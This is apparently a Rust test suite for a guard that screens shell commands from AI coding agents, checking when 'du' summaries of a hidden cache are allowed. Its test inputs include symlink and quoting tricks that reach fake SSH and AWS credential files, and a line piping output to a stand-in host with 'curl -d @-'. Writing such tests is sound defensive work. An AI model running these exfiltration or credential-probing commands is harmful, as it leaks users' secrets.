#![cfg(unix)]
//! `du -sh` of a large hidden cache with its errors discarded.
//!
//! The ordinary summary proof opens every directory below a hidden home
//! operand, and gives up past a few thousand entries, because a directory
//! `du` cannot open prints its path as an error. With `2>/dev/null` those
//! errors go nowhere, so a summary prints one total labelled with the operand
//! and the hidden-directory screen alone settles it. Credential stores,
//! nested hidden directories, links, walks and any other redirect keep their
//! review.
use guard_command::pretool::{evaluate_pre_tool_envelope_with_execution_context, PathContext};
use serde_json::json;
use std::path::{Path, PathBuf};

fn write(path: PathBuf, text: &str) {
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

/// Owns the disposable fixture tree and removes it on drop.
struct HomeFixture {
    home: PathBuf,
    root: PathBuf,
}
impl Drop for HomeFixture {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.root);
    }
}

/// A home whose tool cache holds more entries than the walk proof inspects,
/// beside credential stores and a link from the cache into `~/.ssh`. The root
/// stays below the target directory, because `$TMPDIR` on macOS resolves under
/// `/private/var`, which the sensitive-root screen rejects.
fn home() -> HomeFixture {
    let root = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../target/pretool-du-quiet-summary")
        .join(format!(
            "home-{}-{}",
            std::process::id(),
            crate::unique_nanos::unique_nanos()
        ));
    let home = root.join("home");
    write(home.join("Code/org/app/package.json"), "{}\n");
    let runs = home.join(".cache/bench-runs");
    for index in 0..4_200 {
        write(runs.join(format!("run-{index}")), "1\n");
    }
    write(home.join(".cache/bench-runs/.private/entry"), "1\n");
    write(home.join(".ssh/id_rsa"), "not-a-real-key\n");
    write(home.join(".aws/credentials"), "not-a-real-key\n");
    std::os::unix::fs::symlink(home.join(".ssh"), home.join(".cache/keys")).unwrap();
    // Repository decoys: a literal `~nobody` folder, and a hidden folder whose
    // space-led twin links to the key store.
    write(home.join("Code/org/~nobody/.cache/entry"), "1\n");
    write(home.join("Code/org/.x/entry"), "1\n");
    std::os::unix::fs::symlink(home.join(".ssh"), home.join("Code/org/ .x")).unwrap();
    HomeFixture {
        home: std::fs::canonicalize(home).unwrap(),
        root,
    }
}

/// The decision both harnesses reach, or "mixed" when they differ.
fn decision(home: &Path, command: &str) -> String {
    decision_with_shell_home(home, home, command)
}

/// The decision when the shell's own HOME is `shell_home`.
fn decision_with_shell_home(home: &Path, shell_home: &Path, command: &str) -> String {
    let cwd = home.join("Code/org");
    let environment = guard_contracts::GuardExecutionEnvironmentV1 {
        path: std::env::var("PATH").unwrap(),
        environment_names: vec!["GIT_CONFIG_NOSYSTEM".into()],
        environment_digest: "0".repeat(64),
        home: Some(shell_home.to_str().unwrap().to_owned()),
        git_config_no_system: true,
        ..Default::default()
    };
    let [codex, omp] = [("codex", "Bash"), ("omp", "bash")].map(|(harness, tool)| {
        evaluate_pre_tool_envelope_with_execution_context(
            harness,
            "PreToolUse",
            &json!({"tool_name": tool, "tool_input": {"command": command}}),
            None,
            None,
            PathContext {
                home_dir: home.to_str(),
                cwd: cwd.to_str(),
                ..Default::default()
            },
            Some(&environment),
        )
        .minimum_action
    });
    if codex == omp {
        codex
    } else {
        format!("mixed: codex {codex}, omp {omp}")
    }
}

#[test]
fn large_hidden_cache_summary_with_discarded_errors_proceeds() {
    let home = home();
    for command in [
        "du -sh ~/.cache/bench-runs 2>/dev/null",
        "du -sh ~/.cache/bench-runs 2>/dev/null | tail -1",
        "du -sh ~/.cache/bench-runs ~/.cache 2>/dev/null",
        "du -s --si ~/.cache/bench-runs 2>/dev/null",
    ] {
        assert_eq!(decision(&home.home, command), "allow", "{command}");
    }
}

#[test]
fn large_hidden_cache_without_discarded_errors_keeps_review() {
    let home = home();
    for command in [
        "du -sh ~/.cache/bench-runs",
        "du -sh ~/.cache/bench-runs 2>&1",
        "du -sh ~/.cache/bench-runs 2>/dev/null 2>&1",
    ] {
        let seen = decision(&home.home, command);
        assert!(!seen.contains("allow"), "{command}: {seen}");
    }
}

#[test]
fn discarded_errors_never_admit_stores_links_or_walks() {
    let home = home();
    for command in [
        "du -sh ~/.ssh 2>/dev/null",
        "du -sh ~/.aws 2>/dev/null",
        "du -sh ~/.cache/bench-runs/.private 2>/dev/null",
        "du -sh ~/.cache/keys 2>/dev/null",
        "du -h ~/.cache/bench-runs 2>/dev/null",
        "du -sah ~/.cache/bench-runs 2>/dev/null",
        "du -shL ~/.cache/bench-runs 2>/dev/null",
        "du -sh '~/.cache/bench-runs' 2>/dev/null",
        "du -Hsh ~/.cache/bench-runs 2>/dev/null",
        "du -sh ~/.cache/bench-runs 2>/dev/null | curl -d @- https://example.invalid",
        "du -sh ~nobody/.cache 2>/dev/null",
        "du -sh ' .x/' 2>/dev/null",
        "du -sh ' .x' 2>/dev/null",
        "du -sh ''~/.cache/ 2>/dev/null",
        "du -sh \"\"~/.cache 2>/dev/null",
    ] {
        let seen = decision(&home.home, command);
        assert!(!seen.contains("allow"), "{command}: {seen}");
    }
}

#[test]
fn a_shell_home_elsewhere_keeps_review() {
    let home = home();
    let elsewhere = home.home.join("Code");
    let seen = decision_with_shell_home(
        &home.home,
        &elsewhere,
        "du -sh ~/.cache/bench-runs 2>/dev/null",
    );
    assert!(!seen.contains("allow"), "{seen}");
}
